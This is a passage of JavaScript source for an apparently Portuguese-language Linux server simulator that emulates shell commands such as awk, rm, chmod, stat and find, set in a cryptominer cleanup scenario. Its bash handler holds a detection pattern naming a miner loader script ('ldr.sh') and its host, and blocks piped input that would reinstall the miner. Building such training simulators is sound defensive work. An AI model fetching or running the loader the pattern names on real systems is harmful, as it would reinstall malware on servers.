      const t = peek();
      if (t.t === 'kw' && (t.v === 'print' || t.v === 'printf')) {
        p++;
        const args = [];
        const paren = peek().t === '(' && t.v === 'printf';
        if (paren) p++;
        while (!['}', ';', 'eof', ')', '>'].includes(peek().t)) { args.push(expr()); if (peek().t === ',') p++; else break; }
        if (paren) eat(')');
        if (t.v === 'print') return (x) => x.out.push(args.length ? args.map((e) => fmtNum(e(x))).join(x.OFS) : x.line);
        return (x) => { const s = sprintf(String(args[0](x)), args.slice(1).map((e) => e(x))); x.out.push(...(x.pend + s).split('\n').slice(0, -1).map((l, i) => l)); x.pend = s.includes('\n') ? s.slice(s.lastIndexOf('\n') + 1) : x.pend + s; if (s.includes('\n')) { /* linhas já emitidas */ } };
      }
      if (t.t === 'kw' && t.v === 'next') { p++; return (x) => { x.next = true; }; }
      if (t.t === 'kw' && t.v === 'if') {
        p++; eat('('); const cnd = expr(); eat(')');
        const body = block();
        let els = null;
        if (peek().t === ';') { const save = p; p++; if (!(peek().t === 'kw' && peek().v === 'else')) p = save; }
        if (peek().t === 'kw' && peek().v === 'else') { p++; els = block(); }
        return (x) => { if (truthy(cnd(x))) body(x); else if (els) els(x); };
      }
      if (t.t === '{') return block();
      const e = expr();
      return (x) => { e(x); };
    }
    function block() {
      if (peek().t !== '{') { const s = stmt(); return s; }
      eat('{');
      const list = [];
      while (peek().t !== '}') { if (peek().t === ';') { p++; continue; } list.push(stmt()); }
      eat('}');
      return (x) => { for (const s of list) { if (x.next) return; s(x); } };
    }
    const rules = [];
    while (peek().t !== 'eof') {
      if (peek().t === ';') { p++; continue; }
      let pat = null, kind = 'main';
      if (peek().t === 'kw' && (peek().v === 'BEGIN' || peek().v === 'END')) { kind = toks[p++].v; }
      else if (peek().t !== '{') {
        const a = expr();
        if (peek().t === ',') { p++; const b = expr(); let on = false; pat = (x) => { if (!on) { if (truthy(a(x))) { on = true; if (truthy(b(x))) on = false; return true; } return false; } if (truthy(b(x))) on = false; return true; }; }
        else pat = (x) => truthy(a(x));
      }
      const act = peek().t === '{' ? block() : (x) => x.out.push(x.line);
      rules.push({ kind, pat, act });
    }
    return rules;
  }
  const isNum = (v) => v !== '' && v != null && !isNaN(+v);
  const truthy = (v) => (typeof v === 'number' ? v !== 0 : v !== '' && v != null && !(isNum(v) && +v === 0));
  const fmtNum = (v) => (typeof v === 'number' ? (Number.isInteger(v) ? String(v) : String(+v.toFixed(6))) : String(v));
  function getVar(r, name) { if (name === 'NR') return r.NR; if (name === 'NF') return r.f.length; if (name === 'FS') return r.FS; if (name === 'OFS') return r.OFS; return r.v[name] != null ? r.v[name] : ''; }
  function sprintf(fmt, args) {
    let k = 0;
    return fmt.replace(/\\n/g, '\n').replace(/\\t/g, '\t').replace(/%(-?)(\d*)(?:\.(\d+))?([sdifxXcoe%])/g, (m, left, wd, prec, ty) => {
      if (ty === '%') return '%';
      let v = args[k++];
      if (v == null) v = ty === 's' ? '' : 0;
      let s;
      if (ty === 's') s = prec ? String(v).slice(0, +prec) : String(v);
      else if (ty === 'd' || ty === 'i') s = String(Math.trunc(+v || 0));
      else if (ty === 'f' || ty === 'e') s = (+v || 0).toFixed(prec != null ? +prec : 6);
      else if (ty === 'x' || ty === 'X') { s = (Math.trunc(+v || 0)).toString(16); if (ty === 'X') s = s.toUpperCase(); }
      else if (ty === 'o') s = (Math.trunc(+v || 0)).toString(8);
      else if (ty === 'c') s = typeof v === 'number' ? String.fromCharCode(v) : String(v)[0] || '';
      if (wd) s = left ? pad(s, +wd) : lpad(s, +wd);
      return s;
    });
  }
  CMD.awk = (c) => {
    const { f, pos } = getopt(c.args, 'Fv', []);
    if (!pos.length) { c.err('usage: awk [POSIX or GNU style options] -f progfile [--] file ...'); c.code = 2; return; }
    const prog = pos.shift();
    let rules;
    try { rules = awkCompile(prog); } catch (e) { c.err('awk: cmd. line:1: ' + prog); c.err('awk: cmd. line:1: ^ ' + e.message); c.code = 2; return; }
    const FS = f.F != null ? (f.F === '\\t' || f.F === 't' ? '\t' : f.F) : ' ';
    const st = { v: {}, out: [], NR: 0, FS, OFS: ' ', pend: '', line: '', f: [] };
    if (f.v) { const [k, val] = String(f.v).split('='); st.v[k] = val; }
    const split = (l) => (FS === ' ' ? l.trim().split(/\s+/).filter(Boolean) : l.split(FS.length > 1 ? new RegExp(FS) : FS));
    for (const r of rules) if (r.kind === 'BEGIN') r.act(st);
    for (const i of inputs(c, pos, 'awk')) {
      const lines = i.lines.length && i.lines[i.lines.length - 1] === '' && i.node ? i.lines.slice(0, -1) : i.lines;
      for (const l of lines) {
        st.NR++; st.line = l; st.f = split(l); st.next = false;
        for (const r of rules) { if (r.kind !== 'main') continue; if (st.next) break; if (!r.pat || r.pat(st)) r.act(st); }
      }
    }
    st.next = false;
    for (const r of rules) if (r.kind === 'END') r.act(st);
    if (st.pend) st.out.push(st.pend);
    for (const l of st.out) c.out(fmtNum(l));
  };

  CMD.echo = (c) => {
    let args = c.args.slice();
    let nl = true, esc = false;
    while (args.length && /^-[neE]+$/.test(args[0])) { if (args[0].includes('n')) nl = false; if (args[0].includes('e')) esc = true; args.shift(); }
    let s = args.join(' ');
    if (esc) s = s.replace(/\\n/g, '\n').replace(/\\t/g, '\t').replace(/\\e\[[\d;]*m|\\033\[[\d;]*m/g, '');
    s.split('\n').forEach((l) => c.out(l));
    void nl;
  };
  CMD.printf = (c) => {
    if (!c.args.length) { c.err('printf: usage: printf [-v var] format [arguments]'); c.code = 2; return; }
    const s = sprintf(c.args[0], c.args.slice(1));
    const parts = s.split('\n');
    if (parts[parts.length - 1] === '') parts.pop();
    parts.forEach((l) => c.out(l));
  };
  CMD.true = () => {};
  CMD[':'] = () => {};
  CMD.false = (c) => { c.code = 1; };
  CMD.sleep = (c) => { if (!c.args.length) c.err('sleep: missing operand'); };
  CMD.export = (c) => {
    if (!c.args.length || c.args[0] === '-p') { for (const k of [...c.sh.exported].sort()) if (c.sh.vars[k] != null) c.out('declare -x ' + k + '="' + c.sh.vars[k] + '"'); return; }
    for (const a of c.args) { const m = a.match(/^([A-Za-z_]\w*)(=(.*))?$/); if (!m) { c.err("-bash: export: `" + a + "': not a valid identifier"); continue; } if (m[2]) c.sh.vars[m[1]] = m[3]; c.sh.exported.add(m[1]); }
  };
  CMD.unset = (c) => { for (const a of c.args) { delete c.sh.vars[a]; c.sh.exported.delete(a); } };
  CMD.set = (c) => { if (c.args.length) return; for (const k of Object.keys(c.sh.vars).sort()) c.out(k + '=' + (/\s/.test(c.sh.vars[k]) ? "'" + c.sh.vars[k] + "'" : c.sh.vars[k])); };
  CMD.env = CMD.printenv = (c) => {
    const vars = Object.assign({}, c.sh.vars, { PWD: c.env.ctx.cwd, _: '/usr/bin/' + c.argv[0] });
    if (c.argv[0] === 'printenv' && c.args.length) { for (const a of c.args) if (vars[a] != null && (c.sh.exported.has(a) || a === 'PWD')) c.out(vars[a]); else c.code = 1; return; }
    if (c.argv[0] === 'env' && c.args.length) { const rest = c.args.filter((a) => !/^\w+=/.test(a)); if (rest.length) { const r = c.run(rest.map((a) => "'" + a + "'").join(' '), c.stdin); c.lines(r.out); c.code = r.code; return; } }
    for (const k of Object.keys(vars)) if (c.sh.exported.has(k) || k === 'PWD' || k === '_') c.out(k + '=' + vars[k]);
  };
  CMD.alias = (c) => {
    if (!c.args.length) { for (const k of Object.keys(c.sh.aliases).sort()) c.out('alias ' + k + "='" + c.sh.aliases[k] + "'"); return; }
    for (const a of c.args) { const m = a.match(/^([^=]+)=(.*)$/); if (m) c.sh.aliases[m[1]] = m[2]; else if (c.sh.aliases[a]) c.out('alias ' + a + "='" + c.sh.aliases[a] + "'"); else c.err('-bash: alias: ' + a + ': not found'); }
  };
  CMD.unalias = (c) => { for (const a of c.args) { if (a === '-a') c.sh.aliases = {}; else if (c.sh.aliases[a]) delete c.sh.aliases[a]; else c.err('-bash: unalias: ' + a + ': not found'); } };
  const BUILTINS = ['cd', 'pwd', 'echo', 'printf', 'export', 'unset', 'set', 'alias', 'unalias', 'type', 'source', '.', 'exit', 'logout', 'history', 'true', 'false', 'test', '[', 'command', 'help', 'umask', 'ulimit', 'kill', 'read', 'wait', 'jobs', 'fg', 'bg', 'exec', 'eval', 'hash', 'times', 'shopt', 'declare', 'local'];
  function whichPath(c, name) {
    const fs = c.fs;
    for (const d of (c.sh.vars.PATH || '').split(':')) {
      const n = fs.stat(d + '/' + name);
      if (n && n.t !== 'd') return d + '/' + name;
    }
    return null;
  }
  const isCmd = (c, name) => !!(CMD[name] || RUN1.has(name)) && !(BIN_PKG[name] && !installed(c.env.dev, BIN_PKG[name])) && !(ONLY[name] && !ONLY[name].includes(LF().distroId(c.env.dev)));
  CMD.which = (c) => {
    const { pos } = getopt(c.args, '');
    let ok = true;
    for (const n of pos) { const p = isCmd(c, n) || whichPath(c, n) ? whichPath(c, n) : null; if (p) c.out(p); else ok = false; }
    if (!ok) c.code = 1;
  };
  CMD.type = (c) => {
    for (const n of c.args.filter((a) => !a.startsWith('-'))) {
      if (c.sh.aliases[n]) c.out(n + " is aliased to `" + c.sh.aliases[n] + "'");
      else if (BUILTINS.includes(n)) c.out(n + ' is a shell builtin');
      else { const p = isCmd(c, n) ? whichPath(c, n) : null; if (p) c.out(n + ' is ' + (c.args.includes('-a') ? p : 'hashed (' + p + ')')); else c.err('-bash: type: ' + n + ': not found'); }
    }
  };
  CMD.command = (c) => {
    if (c.args[0] === '-v' || c.args[0] === '-V') { for (const n of c.args.slice(1)) { const p = c.sh.aliases[n] ? 'alias ' + n + "='" + c.sh.aliases[n] + "'" : BUILTINS.includes(n) ? n : isCmd(c, n) ? whichPath(c, n) : null; if (p) c.out(p); else c.code = 1; } return; }
    const r = c.run(c.args.map((a) => "'" + a + "'").join(' '), c.stdin); c.lines(r.out); c.code = r.code;
  };
  CMD.history = (c) => {
    const h = c.env.session.history;
    if (c.args[0] === '-c') { h.length = 0; return; }
    const n = c.args[0] && /^\d+$/.test(c.args[0]) ? +c.args[0] : h.length;
    h.slice(-n).forEach((l, i) => c.out(lpad(h.length - Math.min(n, h.length) + i + 1, 5) + '  ' + l));
  };
  CMD.source = CMD['.'] = (c) => {
    if (!c.args.length) { c.err('-bash: source: filename argument required'); c.code = 2; return; }
    const n = c.fs.stat(c.abs(c.args[0]));
    if (!n) { c.err('-bash: ' + c.args[0] + ': No such file or directory'); return; }
    const lines = c.fs.read(n).map(txt).filter((l) => /^\s*(alias|export|[A-Za-z_]\w*=)/.test(l));
    for (const l of lines) c.run(l.trim());
  };
  CMD.bash = CMD.sh = (c) => {
    const { f, pos } = getopt(c.args, 'c');
    if (f.c) { const r = c.run(f.c, c.stdin); c.lines(r.out); c.code = r.code; return; }
    if (pos.length) { const n = c.fs.stat(c.abs(pos[0])); if (!n) { c.err(c.argv[0] + ': ' + pos[0] + ': No such file or directory'); c.code = 127; return; } const res = { out: [], err: [], notes: [], code: 0 }; runScript(c, res, n); c.lines(res.out); res.err.forEach((e) => c.err(e)); res.notes.forEach((x) => c.note(x.t)); c.code = res.code; return; }
    if (c.stdin && c.stdin.length) { if (c.stdin.some((l) => /198\.51\.100\.77|ldr\.sh/.test(l))) { c.note('(recusado pelo NOC: isso reinstalaria o minerador)'); c.code = 1; return; } for (const l of c.stdin) { const r = c.run(l); c.lines(r.out); } return; }
    c.note('(subshell interativo não é simulado: você já está no bash do servidor)');
  };
  CMD.test = CMD['['] = (c) => {
    let a = c.args.slice();
    if (c.argv[0] === '[') { if (a[a.length - 1] !== ']') { c.err("-bash: [: missing `]'"); c.code = 2; return; } a = a.slice(0, -1); }
    let neg = false;
    if (a[0] === '!') { neg = true; a = a.slice(1); }
    let r = false;
    if (a.length === 1) r = a[0] !== '';
    else if (a.length === 2) {
      const n = c.fs.stat(c.abs(a[1]));
      r = { '-e': !!n, '-f': !!n && n.t === 'f', '-d': !!n && n.t === 'd', '-L': !!c.fs.stat(c.abs(a[1]), true) && c.fs.stat(c.abs(a[1]), true).t === 'l', '-s': !!n && c.fs.size(n) > 0, '-x': !!n && /x/.test(n.mode || ''), '-r': !!n, '-w': !!n && !n.ro, '-z': a[1] === '', '-n': a[1] !== '' }[a[0]] || false;
    } else if (a.length === 3) {
      const [x, op, y] = a;
      r = { '=': x === y, '==': x === y, '!=': x !== y, '-eq': +x === +y, '-ne': +x !== +y, '-gt': +x > +y, '-lt': +x < +y, '-ge': +x >= +y, '-le': +x <= +y }[op] || false;
    }
    c.code = r !== neg ? 0 : 1;
  };
  CMD.umask = (c) => c.out(c.args.includes('-S') ? 'u=rwx,g=rx,o=rx' : '0022');
  CMD.ulimit = (c) => c.lines(c.args.includes('-a') ? ['real-time non-blocking time  (microseconds, -R) unlimited', 'core file size              (blocks, -c) 0', 'data seg size               (kbytes, -d) unlimited', 'file size                   (blocks, -f) unlimited', 'max locked memory           (kbytes, -l) 8192', 'max memory size             (kbytes, -m) unlimited', 'open files                          (-n) 1024', 'pipe size                (512 bytes, -p) 8', 'stack size                  (kbytes, -s) 8192', 'cpu time                   (seconds, -t) unlimited', 'max user processes                  (-u) 1031244', 'virtual memory              (kbytes, -v) unlimited'] : ['unlimited']);
  CMD.jobs = () => {};
  CMD.wait = () => {};
  CMD.read = (c) => { const names = c.args.filter((a) => !a.startsWith('-')); const vals = ((c.stdin || [])[0] || '').split(/\s+/); names.forEach((n, i) => { c.sh.vars[n] = i === names.length - 1 ? vals.slice(i).join(' ') : vals[i] || ''; }); };
  CMD.eval = (c) => { const r = c.run(c.args.join(' '), c.stdin); c.lines(r.out); c.code = r.code; };
  CMD.sudo = (c) => {
    const a = c.args.filter((x, i) => !(i === 0 && /^-[EHnS]+$/.test(x)));
    if (!a.length || a[0] === '-i' || a[0] === '-s' || (a[0] === 'su' && a.length <= 2) || (a[0] === '-u' && a[1] === 'root' && a.length === 2)) return;
    if (a[0] === '-u') { c.err('sudo: o simulador só tem a conta root nesta sessão'); return; }
    const r = c.run(a.map((x) => "'" + x.replace(/'/g, "'\\''") + "'").join(' '), c.stdin);
    for (const o of r.out) { if (typeof o === 'object' && o.c === 'err') c.err(o.t); else if (typeof o === 'object' && o.c === 'dim') c.note(o.t); else c.lines([o]); }
    c.code = r.code;
  };
  CMD.su = (c) => { if (c.args.some((a) => a !== '-' && a !== 'root' && a !== '-l')) c.err('su: o simulador só tem a conta root nesta sessão'); };
  CMD.basename = (c) => { const { pos } = getopt(c.args, 'as'); if (!pos.length) return c.err('basename: missing operand'); let b = pos[0].replace(/\/+$/, '').split('/').pop() || '/'; if (pos[1] && b.endsWith(pos[1])) b = b.slice(0, -pos[1].length); c.out(b); };
  CMD.dirname = (c) => { if (!c.args.length) return c.err('dirname: missing operand'); for (const a of c.args) { const s = a.replace(/\/+$/, ''); const i = s.lastIndexOf('/'); c.out(i < 0 ? '.' : i === 0 ? '/' : s.slice(0, i)); } };
  CMD.realpath = (c) => { for (const a of c.args.filter((x) => !x.startsWith('-'))) { const n = c.fs.stat(c.abs(a)); if (!n) c.err('realpath: ' + a + ': No such file or directory'); else c.out(n.path); } };
  CMD.readlink = (c) => {
    const { f, pos } = getopt(c.args, '');
    for (const a of pos) {
      if (f.f || f.e || f.m) { const n = c.fs.stat(c.abs(a)); if (n) c.out(n.path); else c.code = 1; continue; }
      const n = c.fs.stat(c.abs(a), true);
      if (n && n.t === 'l') c.out(n.target); else c.code = 1;
    }
  };

  // arquivos
  const fsErrMsg = { noent: 'No such file or directory', isdir: 'Is a directory', notdir: 'Not a directory', ro: 'Permission denied', exist: 'File exists', protect: 'Operation not permitted', root: 'Device or resource busy' };
  CMD.touch = (c) => {
    const { pos } = getopt(c.args, 'drt');
    if (!pos.length) return c.err('touch: missing file operand');
    for (const a of pos) {
      const p = c.abs(a);
      const n = c.fs.stat(p);
      const r = n ? c.fs.setAttr(p, { mtime: c.env.state.time.hour }) : c.fs.write(p, []);
      if (r.err) c.err("touch: cannot touch '" + a + "': " + fsErrMsg[r.err]);
    }
  };
  CMD.mkdir = (c) => {
    const { f, pos } = getopt(c.args, 'm');
    if (!pos.length) return c.err('mkdir: missing operand');
    for (const a of pos) {
      const r = c.fs.mkdir(c.abs(a), f.p);
      if (r.err) c.err("mkdir: cannot create directory '" + a + "': " + fsErrMsg[r.err]);
      else if (f.v) c.out("mkdir: created directory '" + a + "'");
    }
  };
  CMD.rmdir = (c) => {
    for (const a of c.args.filter((x) => !x.startsWith('-'))) {
      const n = c.fs.stat(c.abs(a));
      if (!n) { c.err("rmdir: failed to remove '" + a + "': No such file or directory"); continue; }
      if (n.t !== 'd') { c.err("rmdir: failed to remove '" + a + "': Not a directory"); continue; }
      if ((c.fs.list(n) || []).length) { c.err("rmdir: failed to remove '" + a + "': Directory not empty"); continue; }
      const r = c.fs.remove(c.abs(a));
      if (r.err) c.err("rmdir: failed to remove '" + a + "': " + fsErrMsg[r.err]);
    }
  };
  CMD.rm = (c) => {
    const { f, pos } = getopt(c.args, '');
    const rec = f.r || f.R || f.recursive;
    const force = f.f || f.force;
    if (!pos.length) { if (!force) { c.err('rm: missing operand'); c.err("Try 'rm --help' for more information."); } return; }
    const todo = [];
    for (const a of pos) {
      const p = c.abs(a);
      if (p === '/' && !f['no-preserve-root']) { c.err("rm: it is dangerous to operate recursively on '/'"); c.err('rm: use --no-preserve-root to override this failsafe'); continue; }
      const n = c.fs.stat(p, true);
      if (!n) { if (!force) c.err("rm: cannot remove '" + a + "': No such file or directory"); continue; }
      if (n.t === 'd' && !rec) { c.err("rm: cannot remove '" + a + "': Is a directory"); continue; }
      todo.push({ a, p, n });
    }
    const doRm = (x) => {
      const r = c.fs.remove(x.p);
      if (r.err === 'protect') { c.err("rm: cannot remove '" + (r.node && r.node.path !== x.p ? r.node.path : x.a) + "': Operation not permitted"); c.note('(bloqueado pelo NOC: ' + r.msg + ')'); }
      else if (r.err) c.err("rm: cannot remove '" + x.a + "': " + fsErrMsg[r.err]);
      else if (f.v) c.out("removed '" + x.a + "'");
    };
    if ((f.i || f.interactive) && !force && todo.length) {
      const ctx = c.env.ctx;
      // pergunta encadeada (uma por arquivo)
      let k = 0;
      const step = (e2, ans) => {
        const x = todo[k];
        if (/^y/i.test(ans.trim())) { const fs2 = LF().fs(e2); const r = fs2.remove(fs2.abs(ctx.cwd, x.a)); if (r.err === 'protect') { e2.err("rm: cannot remove '" + x.a + "': Operation not permitted"); e2.dim('(bloqueado pelo NOC: ' + r.msg + ')'); } else if (r.err) e2.err("rm: cannot remove '" + x.a + "': " + fsErrMsg[r.err]); }
        k++;
        if (k < todo.length) { const y = todo[k]; e2.out("rm: remove " + (y.n.t === 'd' ? 'directory' : 'regular file') + " '" + y.a + "'? "); ctx.pending = step; }
      };
      const x = todo[0];
      c.out("rm: remove " + (x.n.t === 'd' ? 'directory' : c.fs.size(x.n) ? 'regular file' : 'regular empty file') + " '" + x.a + "'? ");
      ctx.pending = step;
      return;
    }
    todo.forEach(doRm);
  };
  CMD.cp = (c) => {
    const { f, pos } = getopt(c.args, 't');
    if (pos.length < 2) { c.err(pos.length ? "cp: missing destination file operand after '" + pos[0] + "'" : 'cp: missing file operand'); return; }
    const dest = pos.pop();
    const dn = c.fs.stat(c.abs(dest));
    for (const s of pos) {
      const sn = c.fs.stat(c.abs(s));
      if (!sn) { c.err("cp: cannot stat '" + s + "': No such file or directory"); continue; }
      if (sn.t === 'd' && !(f.r || f.R || f.a)) { c.err("cp: -r not specified; omitting directory '" + s + "'"); continue; }
      const target = dn && dn.t === 'd' ? c.fs.join(dn.path, sn.name) : c.abs(dest);
      const r = c.fs.copy(sn.path, target);
      if (r.err) c.err("cp: cannot create regular file '" + dest + "': " + fsErrMsg[r.err]);
      else if (f.v) c.out("'" + s + "' -> '" + dest + "'");
    }
  };
  CMD.mv = (c) => {
    const { f, pos } = getopt(c.args, 't');
    if (pos.length < 2) { c.err(pos.length ? "mv: missing destination file operand after '" + pos[0] + "'" : 'mv: missing file operand'); return; }
    const dest = pos.pop();
    const dn = c.fs.stat(c.abs(dest));
    for (const s of pos) {
      const sn = c.fs.stat(c.abs(s), true);
      if (!sn) { c.err("mv: cannot stat '" + s + "': No such file or directory"); continue; }
      if (sn.protect) { c.err("mv: cannot move '" + s + "': Operation not permitted"); c.note('(bloqueado pelo NOC: ' + sn.protect + ')'); continue; }
      const target = dn && dn.t === 'd' ? c.fs.join(dn.path, sn.name) : c.abs(dest);
      const r = sn.t === 'l' ? c.fs.link(sn.target, target) : c.fs.copy(sn.path, target);
      if (r.err) { c.err("mv: cannot move '" + s + "' to '" + dest + "': " + fsErrMsg[r.err]); continue; }
      c.fs.remove(sn.path);
      if (f.v) c.out("renamed '" + s + "' -> '" + dest + "'");
    }
  };
  CMD.ln = (c) => {
    const { f, pos } = getopt(c.args, '');
    if (pos.length < 2) return c.err('ln: missing file operand');
    if (!f.s) { const sn = c.fs.stat(c.abs(pos[0])); if (!sn) return c.err("ln: failed to access '" + pos[0] + "': No such file or directory"); const r = c.fs.copy(sn.path, c.abs(pos[1])); if (r.err) c.err("ln: failed to create hard link '" + pos[1] + "': " + fsErrMsg[r.err]); return; }
    const dn = c.fs.stat(c.abs(pos[1]));
    const target = dn && dn.t === 'd' ? c.fs.join(dn.path, pos[0].split('/').pop()) : c.abs(pos[1]);
    if (f.f) c.fs.remove(target);
    const r = c.fs.link(pos[0], target);
    if (r.err) c.err("ln: failed to create symbolic link '" + pos[1] + "': " + fsErrMsg[r.err]);
  };
  function octalToMode(o) { return String(o).padStart(3, '0').slice(-3).split('').map((d) => { d = +d; return (d & 4 ? 'r' : '-') + (d & 2 ? 'w' : '-') + (d & 1 ? 'x' : '-'); }).join(''); }
  CMD.chmod = (c) => {
    const { pos } = getopt(c.args.filter((a) => !/^[ugoa]*[-+=][rwxXst]+$/.test(a) || a.startsWith('-R')), 'R');
    const modeArg = c.args.find((a) => /^[0-7]{3,4}$/.test(a) || /^[ugoa]*[-+=][rwxXst]+$/.test(a) || /^[ugoa]*[-+=][rwxXst]+(,[ugoa]*[-+=][rwxXst]+)*$/.test(a));
    const files = pos.filter((a) => a !== modeArg);
    if (!modeArg || !files.length) return c.err('chmod: missing operand');
    for (const fl of files) {
      const n = c.fs.stat(c.abs(fl));
      if (!n) { c.err("chmod: cannot access '" + fl + "': No such file or directory"); continue; }
      let mode = (n.mode || (n.t === 'd' ? 'rwxr-xr-x' : 'rw-r--r--')).slice(0, 9).split('');
      if (/^[0-7]+$/.test(modeArg)) mode = octalToMode(modeArg).split('');
      else for (const part of modeArg.split(',')) {
        const m = part.match(/^([ugoa]*)([-+=])([rwxXst]+)$/);
        const who = (m[1] || 'a').replace('a', 'ugo');
        for (const w of who) {
          const base = { u: 0, g: 3, o: 6 }[w];
          for (const p of m[3]) {
            const k = { r: 0, w: 1, x: 2, X: 2 }[p];
            if (k == null) continue;
            mode[base + k] = m[2] === '-' ? '-' : p === 'X' ? 'x' : p;
          }
        }
      }
      const r = c.fs.setAttr(c.abs(fl), { mode: mode.join('') });
      if (r.err) c.err("chmod: changing permissions of '" + fl + "': " + fsErrMsg[r.err]);
    }
  };
  CMD.chown = (c) => {
    const { pos } = getopt(c.args, '');
    if (pos.length < 2) return c.err('chown: missing operand');
    const [u, g] = pos[0].split(/[:.]/);
    const users = LF().PASSWD[LF().distroId(c.env.dev)].map((l) => l.split(':')[0]);
    if (u && !users.includes(u)) return c.err("chown: invalid user: '" + pos[0] + "'");
    for (const fl of pos.slice(1)) {
      const r = c.fs.setAttr(c.abs(fl), Object.assign(u ? { owner: u } : {}, g ? { group: g } : {}));
      if (r.err) c.err("chown: cannot access '" + fl + "': " + fsErrMsg[r.err]);
    }
  };
  CMD.chgrp = (c) => CMD.chown(Object.assign(c, { args: [':' + c.args[0]].concat(c.args.slice(1)) }));
  CMD.stat = (c) => {
    const { f, pos } = getopt(c.args, 'c', ['format']);
    if (!pos.length) return c.err('stat: missing operand');
    for (const a of pos) {
      const n = c.fs.stat(c.abs(a), !f.L);
      if (!n) { c.err("stat: cannot statx '" + a + "': No such file or directory"); continue; }
      const sz = c.fs.size(n);
      const m = modeStr(n);
      const oct = '0' + [0, 3, 6].map((k) => (m[k + 1] === 'r' ? 4 : 0) + (m[k + 2] === 'w' ? 2 : 0) + (/[xst]/.test(m[k + 3]) ? 1 : 0)).join('');
      const kind = n.t === 'd' ? 'directory' : n.t === 'l' ? 'symbolic link' : n.dev === 'b' ? 'block special file' : n.dev === 'c' ? 'character special file' : sz ? 'regular file' : 'regular empty file';
      const fmt = f.c || f.format;
      if (fmt) { c.out(String(fmt).replace(/%([nsaAUGFy])/g, (x, k) => ({ n: a, s: String(sz), a: oct.slice(1), A: m, U: n.owner || 'root', G: n.group || 'root', F: kind, y: lsDate(n.mtime, c.env.state.time.hour, true) }[k]))); continue; }
      const t = lsDate(n.mtime, c.env.state.time.hour, true);
      c.lines(['  File: ' + a + (n.t === 'l' ? ' -> ' + n.target : ''), '  Size: ' + pad(sz, 10) + '\tBlocks: ' + pad(blocks(sz) * 2, 10) + ' IO Block: 4096   ' + kind, 'Device: 252,0\tInode: ' + pad(1048576 + hash(n.path) % 900000, 11) + ' Links: ' + (n.t === 'd' ? 2 : 1), 'Access: (' + oct + '/' + m.slice(0, 10) + ')  Uid: (' + lpad(uid(n.owner), 5) + '/' + lpad(n.owner || 'root', 8) + ')   Gid: (' + lpad(uid(n.group), 5) + '/' + lpad(n.group || 'root', 8) + ')', 'Access: ' + t, 'Modify: ' + t, 'Change: ' + t, ' Birth: ' + t]);
    }
  };
  CMD.file = (c) => {
    for (const a of c.args.filter((x) => !x.startsWith('-'))) {
      const n = c.fs.stat(c.abs(a), true);
      if (!n) { c.out(a + ": cannot open `" + a + "' (No such file or directory)"); continue; }
      let d;
      if (n.t === 'd') d = n.sticky || /t$/.test(n.mode || '') ? 'sticky, directory' : 'directory';
      else if (n.t === 'l') d = 'symbolic link to ' + n.target;
      else if (n.dev === 'b') d = 'block special (8/0)';
      else if (n.dev === 'c') d = 'character special (1/3)';
      else if (n.dev === 's') d = 'socket';
      else if (/\.qcow2$/.test(n.name)) d = 'QEMU QCOW2 Image (v3), ' + Math.round(c.fs.size(n) / 0.62) + ' bytes (v3), ' + c.fs.size(n) + ' bytes';
      else if (/\.journal$/.test(n.name)) d = 'Journal file, online, compressed';
      else if (/vmlinuz/.test(n.name)) d = 'Linux kernel x86 boot executable bzImage, version ' + LX().cur().kernel + ', RO-rootFS, swap_dev 0XC, Normal VGA';
      else if (n.name === 'kdevtmpfsi') d = 'ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, stripped';
      else if (n.bin && /x/.test(n.mode || '')) d = 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=' + T.code('bid' + n.name, 40, '0123456789abcdef') + ', for GNU/Linux 3.2.0, stripped';
      else if (n.bin) d = 'data';
      else if (!c.fs.size(n)) d = 'empty';
      else { const first = txt(c.fs.read(n)[0] || ''); d = /^#!.*\b(ba)?sh\b/.test(first) ? 'Bourne-Again shell script, ASCII text executable' : /^<\?xml|^<!--|^<domain/.test(first) ? 'XML 1.0 document, ASCII text' : 'ASCII text'; }
      c.out(a + ': ' + d);
    }
  };
  function sumHex(c, n, len) { return T.code((n.path || '') + c.fs.read(n).map(txt).join('\n') + c.fs.size(n), len, '0123456789abcdef'); }
  CMD.md5sum = (c) => { for (const i of inputs(c, c.args.filter((a) => !a.startsWith('-')), 'md5sum')) c.out(T.code(i.name + i.lines.join('\n'), 32, '0123456789abcdef') + '  ' + (i.name === '(standard input)' ? '-' : i.name)); };
  CMD.sha256sum = (c) => { for (const i of inputs(c, c.args.filter((a) => !a.startsWith('-')), 'sha256sum')) c.out(T.code('s' + i.name + i.lines.join('\n'), 64, '0123456789abcdef') + '  ' + (i.name === '(standard input)' ? '-' : i.name)); };
  void sumHex;
  CMD.find = (c) => {
    const a = c.args.slice();
    const roots = [];
    while (a.length && !a[0].startsWith('-') && a[0] !== '(' && a[0] !== '!') roots.push(a.shift());
    if (!roots.length) roots.push('.');
    const tests = [];
    let maxd = Infinity, mind = 0, del = false, execCmd = null, lsMode = false, printf = null;
    let neg = false;
    for (let i = 0; i < a.length; i++) {
      const k = a[i];
      const v = a[i + 1];
      const add = (fn) => { const ng = neg; tests.push((n, d) => fn(n, d) !== ng); neg = false; };
      if (k === '!' || k === '-not') { neg = true; continue; }
      if (k === '-name' || k === '-iname') { const re = c.fs.globRe(v); const ci = k === '-iname'; add((n) => (ci ? new RegExp(re.source, 'i') : re).test(n.name)); i++; }
      else if (k === '-path' || k === '-wholename') { const re = c.fs.globRe(v.replace(/\//g, '\u0003')); add((n) => re.test(n.path.replace(/\//g, '\u0003'))); i++; }
      else if (k === '-type') { add((n) => (v === 'f' ? n.t === 'f' && !n.dev : v === 'd' ? n.t === 'd' : v === 'l' ? n.t === 'l' : v === 'b' ? n.dev === 'b' : v === 'c' ? n.dev === 'c' : false)); i++; }
      else if (k === '-maxdepth') { maxd = +v; i++; }
      else if (k === '-mindepth') { mind = +v; i++; }
      else if (k === '-size') { const m = v.match(/^([+-]?)(\d+)([ckMG]?)$/); const mult = { c: 1, k: 1024, M: 1048576, G: 1073741824, '': 512 }[m[3]]; add((n) => { const s = c.fs.size(n); const lim = +m[2] * mult; return m[1] === '+' ? s > lim : m[1] === '-' ? s < lim : Math.ceil(s / mult) === +m[2]; }); i++; }
